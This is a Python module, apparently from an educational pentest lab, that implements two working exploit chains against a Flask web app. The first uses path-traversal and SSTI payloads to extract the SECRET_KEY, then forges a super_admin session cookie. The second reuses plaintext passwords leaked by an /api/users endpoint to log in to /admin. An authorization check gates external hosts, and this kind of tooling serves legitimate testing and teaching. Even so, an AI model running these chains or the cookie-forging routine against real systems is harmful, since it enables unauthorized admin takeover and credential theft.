"""Exploit chains: encadenar vulnerabilidades como un pentester real.

Un escaner reporta vulnerabilidades sueltas. Un atacante las ENCADENA.

  CHAIN-1  Flask session forgery (takeover sin credenciales)
    1. Path Traversal / SSTI / debug  ->  exfiltra SECRET_KEY del codigo
    2. Con el SECRET_KEY se FORJA una cookie de sesion de admin
       (Flask firma la sesion con itsdangerous + SECRET_KEY)
    3. Acceso a /admin SIN login -> control total

  CHAIN-2  Information disclosure -> account takeover
    1. /api/users expone credenciales
    2. Se reutiliza el credential en /login -> sesion autenticada

Solo contra targets autorizados. Los payloads son PoC de deteccion,
no cargas destructivas.
"""
from __future__ import annotations

import hashlib
import re
from dataclasses import dataclass, field
from datetime import datetime
from typing import Any, Dict, List, Optional

import requests

from lab import target_policy

try:
    from itsdangerous import URLSafeTimedSerializer  # noqa: F401
    _HAS_ITS = True
except ImportError:
    _HAS_ITS = False


@dataclass
class ChainStep:
    name: str
    ok: bool
    detail: str
    evidence: Dict[str, Any] = field(default_factory=dict)


@dataclass
class ChainResult:
    chain: str
    success: bool
    timestamp: str
    steps: List[ChainStep] = field(default_factory=list)
    impact: str = ""

    def to_dict(self) -> dict:
        from dataclasses import asdict
        return asdict(self)


_SECRET_RE = re.compile(
    r"""SECRET_KEY['"]?\s*[:=]\s*['"]([^'"]{6,})['"]""")


def _extract_secret(text: str) -> Optional[str]:
    if not text:
        return None
    m = _SECRET_RE.search(text)
    if m:
        return m.group(1)
    # variantes: app.secret_key = "..."
    m = re.search(r"""secret_key['"]?\s*[:=]\s*['"]([^'"]{6,})['"]""",
                  text, re.IGNORECASE)
    return m.group(1) if m else None


def _flask_sign_session(secret: str, payload: dict) -> Optional[str]:
    """Replica la firma de cookie de sesion de Flask para FORJARLA.

    Flask usa itsdangerous con:
      salt='cookie-session', serializer=TaggedJSONSerializer,
      signer=HMAC-SHA1, derivacion de clave 'hmac'.
    """
    if not _HAS_ITS:
        return None
    try:
        from flask.json.tag import TaggedJSONSerializer
        from itsdangerous import URLSafeTimedSerializer
        signer_kwargs = {"key_derivation": "hmac",
                         "digest_method": hashlib.sha1}
        s = URLSafeTimedSerializer(
            secret, salt="cookie-session",
            serializer=TaggedJSONSerializer(),
            signer_kwargs=signer_kwargs)
        return s.dumps(payload)
    except Exception:
        return None


# ---------------------------------------------------------------
# Criterio de exito de las cadenas (puro)
# ---------------------------------------------------------------
# Una cadena solo puede declarar TAKEOVER si de verdad aterrizo en el
# panel. El criterio anterior pedia HTTP 200 + la palabra "admin" en el
# cuerpo, y eso marca como exito a un objetivo BIEN protegido que
# responde 200 con el formulario de login: la propia pagina de login de
# /admin contiene la palabra "admin". Ver tests/test_chains_fp.py.

# Un campo de contrasena es la senal mas clara de que seguimos fuera:
# un panel ya autenticado no pide credenciales para mostrarse.
_LOGIN_MARKERS = (
    'type="password"', "type='password'", "type=password",
    'name="password"', "name='password'",
    "iniciar sesion", "iniciar sesión", "inicia sesion",
    "acceso denegado", "credenciales invalidas", "credenciales inválidas",
)

# Senales de que la pagina ES el panel.
_PANEL_MARKERS = ("dashboard", "admin", "panel")


def _looks_like_login(body: str) -> bool:
    """True si la pagina es (o contiene) un formulario de acceso."""
    low = (body or "").lower()
    return any(m in low for m in _LOGIN_MARKERS)


def _is_admin_panel(status: int, url: str, body: str) -> bool:
    """Criterio unico de "estoy dentro del panel".

    Exige las tres cosas: 200, que la URL final no sea el login (util
    cuando se siguen redirecciones) y que el cuerpo tenga marcadores de
    panel SIN marcadores de login. La ultima condicion es la que evita
    el falso positivo: sin ella, cualquier 200 que mencione "admin"
    -incluido el propio formulario de acceso- contaba como takeover.
    """
    if status != 200:
        return False
    if "login" in (url or "").lower():
        return False
    low = (body or "").lower()
    if not any(m in low for m in _PANEL_MARKERS):
        return False
    return not _looks_like_login(low)


def chain_flask_session_forge(base_url: str,
                              timeout: float = 6.0) -> ChainResult:
    """Path Traversal/SSTI/debug -> SECRET_KEY -> cookie admin forjada."""
    base = base_url.rstrip("/")
    res = ChainResult(chain="flask-session-forge", success=False,
                      timestamp=datetime.now().isoformat())
    sess = requests.Session()
    sess.headers["User-Agent"] = "CyberSec-CMS-Lab Chain (Educational)"

    # ---- Paso 1: exfiltrar SECRET_KEY por varios vectores ----
    secret = None
    src = ""
    vectors = [
        ("path-traversal", "GET", f"{base}/download/",
         {"file": "../app.py"}),
        ("path-traversal-cms", "GET", f"{base}/download/",
         {"file": "../cms/app.py"}),
        ("ssti-config", "GET", f"{base}/preview",
         {"template": "{{ config['SECRET_KEY'] }}"}),
        ("ssti-config2", "GET", f"{base}/preview",
         {"template": "{{ config.SECRET_KEY }}"}),
        ("debug-page", "GET", f"{base}/debug", None),
    ]
    for vname, method, url, params in vectors:
        try:
            r = sess.get(url, params=params, timeout=timeout)
        except requests.RequestException:
            continue
        body = r.text or ""
        cand = _extract_secret(body)
        # SSTI puede devolver el secret directo (no como SECRET_KEY=...)
        if not cand and "ssti" in vname and r.status_code == 200:
            # heuristica: el preview devuelve el valor renderizado
            m = re.search(r"<div>([^<]{6,80})</div>", body)
            if m and "{{" not in m.group(1):
                cand = m.group(1).strip()
        if cand and cand.lower() not in ("none", "changeme", ""):
            secret = cand
            src = vname
            res.steps.append(ChainStep(
                "exfiltrar SECRET_KEY", True,
                f"SECRET_KEY obtenido via {vname}",
                {"vector": vname, "secret_preview": secret[:6] + "...",
                 "url": url}))
            break

    if not secret:
        res.steps.append(ChainStep(
            "exfiltrar SECRET_KEY", False,
            "No se pudo exfiltrar el SECRET_KEY (sin path-traversal/"
            "SSTI/debug explotables o secret no embebido)."))
        res.impact = "Cadena detenida en paso 1."
        return res

    # ---- Paso 2: forjar cookie de sesion de admin ----
    forged = _flask_sign_session(secret, {
        "user_id": 1, "username": "admin",
        "role": "super_admin", "_fresh": True,
    })
    if not forged:
        res.steps.append(ChainStep(
            "forjar sesion", False,
            "itsdangerous/flask no disponible para firmar la cookie."))
        res.impact = ("SECRET_KEY exfiltrado pero no se pudo firmar "
                      "(falta itsdangerous).")
        return res
    res.steps.append(ChainStep(
        "forjar cookie de sesion admin", True,
        "Cookie 'session' firmada con el SECRET_KEY robado",
        {"cookie_preview": forged[:24] + "..."}))

    # ---- Paso 3: usar la cookie forjada para entrar a /admin ----
    sess.cookies.clear()
    sess.cookies.set("session", forged)
    try:
        adm = sess.get(f"{base}/admin", timeout=timeout,
                       allow_redirects=False)
    except requests.RequestException as e:
        res.steps.append(ChainStep("acceso a /admin", False, str(e)))
        return res

    got_admin = _is_admin_panel(adm.status_code, adm.url, adm.text)
    if got_admin:
        res.steps.append(ChainStep(
            "acceso a /admin SIN credenciales", True,
            "Panel admin accesible con la cookie forjada",
            {"http_status": adm.status_code,
             "len": len(adm.text)}))
        res.success = True
        res.impact = ("TAKEOVER COMPLETO: con el SECRET_KEY exfiltrado "
                      f"(via {src}) se forjo una sesion de super_admin "
                      "y se accedio al panel sin contrasena.")
    else:
        res.steps.append(ChainStep(
            "acceso a /admin", False,
            f"La cookie forjada no fue aceptada (HTTP {adm.status_code}). "
            "El secret puede ser incorrecto o el server no usa cookie-session."))
        res.impact = "SECRET_KEY exfiltrado; forja no aceptada."
    return res


def chain_disclosure_to_takeover(base_url: str,
                                 timeout: float = 6.0) -> ChainResult:
    """/api/users expone credenciales -> reuso en /login."""
    base = base_url.rstrip("/")
    res = ChainResult(chain="disclosure-to-takeover", success=False,
                      timestamp=datetime.now().isoformat())
    sess = requests.Session()

    try:
        r = sess.get(f"{base}/api/users", timeout=timeout)
        data = r.json() if r.status_code == 200 else {}
    except Exception:
        data = {}
    users = data.get("users") if isinstance(data, dict) else None
    if not (isinstance(users, list) and users):
        res.steps.append(ChainStep(
            "exponer credenciales", False,
            "/api/users no expone usuarios (o requiere auth)."))
        return res

    creds = [(u.get("username"), u.get("password"))
             for u in users
             if isinstance(u, dict) and u.get("password")]
    if not creds:
        res.steps.append(ChainStep(
            "exponer credenciales", False,
            "/api/users responde pero sin campo password."))
        return res
    res.steps.append(ChainStep(
        "exponer credenciales", True,
        f"{len(creds)} credenciales en claro expuestas en /api/users",
        {"sample_user": creds[0][0]}))

    # reusar el primer credential que sea admin/super_admin si hay
    target = None
    for u in users:
        if isinstance(u, dict) and u.get("role") in (
                "admin", "super_admin") and u.get("password"):
            target = (u["username"], u["password"])
            break
    target = target or creds[0]

    sess.cookies.clear()
    try:
        sess.post(f"{base}/login",
                  data={"username": target[0], "password": target[1]},
                  timeout=timeout)
        adm = sess.get(f"{base}/admin", timeout=timeout,
                       allow_redirects=False)
    except requests.RequestException as e:
        res.steps.append(ChainStep("reuso de credencial", False, str(e)))
        return res

    if _is_admin_panel(adm.status_code, adm.url, adm.text):
        res.steps.append(ChainStep(
            "reuso de credencial -> sesion autenticada", True,
            f"Login exitoso como '{target[0]}' con la contrasena filtrada",
            {"user": target[0]}))
        res.success = True
        res.impact = ("ACCOUNT TAKEOVER: la contrasena expuesta por "
                      "/api/users permitio autenticarse directamente.")
    else:
        res.steps.append(ChainStep(
            "reuso de credencial", False,
            f"Login no concedio acceso (HTTP {adm.status_code})."))
    return res


CHAINS = {
    "flask-session-forge": chain_flask_session_forge,
    "disclosure-to-takeover": chain_disclosure_to_takeover,
}


def run_all_chains(base_url: str, timeout: float = 6.0,
                   authorized: bool = False) -> List[ChainResult]:
    # RNF-02: hosts externos solo con autorizacion explicita.
    target_policy.check(base_url, authorized=authorized,
                        what="las exploit chains")
    base_url = target_policy.normalize(base_url)
    return [fn(base_url, timeout) for fn in CHAINS.values()]


if __name__ == "__main__":
    import sys
    tgt = target_policy.cli_target(sys.argv, what="las exploit chains")
    for cr in run_all_chains(tgt,
                             authorized="--authorized" in sys.argv[1:]):
        d = cr.to_dict()
        print(f"\n=== {d['chain']} -> "
              f"{'EXITO' if d['success'] else 'no'} ===")
        for s in d["steps"]:
            print(f"  [{'ok' if s['ok'] else 'x '}] {s['name']}: "
                  f"{s['detail']}")
        if d["impact"]:
            print(f"  impacto: {d['impact']}")
